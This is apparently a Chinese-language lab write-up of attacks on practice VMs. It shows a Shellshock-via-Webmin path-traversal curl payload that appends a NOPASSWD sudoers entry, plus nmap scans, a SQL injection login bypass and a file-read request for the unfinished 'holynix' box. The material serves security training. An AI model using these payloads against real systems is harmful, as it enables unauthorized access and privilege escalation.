`bash --version`，`GNU bash, version 3.2.25(1)-release (i486-pc-linux-gnu)`，远低于4.3版本，我们可以用**shellshock漏洞**提权

`vim shellshockexp.cgi`，写入`#!/bin/bash`

`curl 'http://192.168.32.128:10000/unauthenticated/..%01/..%01/..%01/..%01/..%01/..%01/..%01/..%01/..%01/..%01/..%01/..%01/..%01/..%01/home/vmware/shellshockexp.cgi' -A '() { :; }; /bin/echo "vmware ALL=(ALL)NOPASSWD:ALL" >> /etc/sudoers'`

好吧，这一步也不行，成功的情况只返回一行？

```
<h1>Error - Missing Content-Type Header</h1>
<pre>Failed to exec /usr/local/webmin/mscstyle3/unauthenticated/../../../../../../../../../../../../../../home/vmware/shellshockexp.cgi : Permission denied
</pre>
```

正常来说，`sudo /bin/bash`即可提权成功了

同样的，**Linux内核版本**也较低，可以尝试**内核提权**，找好`exp`即可
`Linux ubuntuvm 2.6.22-14-server`

## 总结

需要关注一些特殊文件的读取权限，看看能否成为突破口；还有就是关注低版本服务的漏洞

# holynix(未完成)

## 主机发现与端口扫描

`nmap -sn 192.168.32.0/24`
`192.168.32.130`
`nmap --min-rate 10000 -p- 192.168.32.130`
只扫出了80端口
扫描脚本也没什么东西，SQL注入这些

## web渗透

一进去是个登陆界面，不是市面上的cms
一开始在用户名处试万能密码，没反应，那就看看报错位置，账密都输入单引号，然后报错了

```
SQL Error:You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''''' at line 1
SQL Statement:SELECT * FROM accounts WHERE username='\'' AND password='''
```

原来用户名这里被转义了

`xx/' or 1=1#`

发现上传，但没权限`Home directory uploading disabled for user alamo`
`Security`这里可以文件读取，但get看不见请求，尝试post
`http://192.168.32.130/index.php?page=ssp.php`
请求体`B=Display+File&text_file_name=ssp%2Femail.txt`
`text_file_name`可以实现文件读取

(可能不更新了)……
